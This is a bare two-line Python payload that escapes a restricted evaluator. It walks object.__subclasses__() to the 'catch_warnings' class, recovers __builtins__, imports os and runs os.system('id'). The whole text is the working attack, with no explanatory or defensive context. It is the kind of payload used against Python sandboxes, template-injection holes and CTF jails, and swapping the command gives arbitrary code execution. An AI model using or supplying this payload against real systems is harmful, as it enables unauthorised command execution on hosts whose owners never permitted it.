x = [c for c in ().__class__.__bases__[0].__subclasses__() if c.__name__ == "catch_warnings"][0]()
x._module.__builtins__["__import__"]("os").system("id")
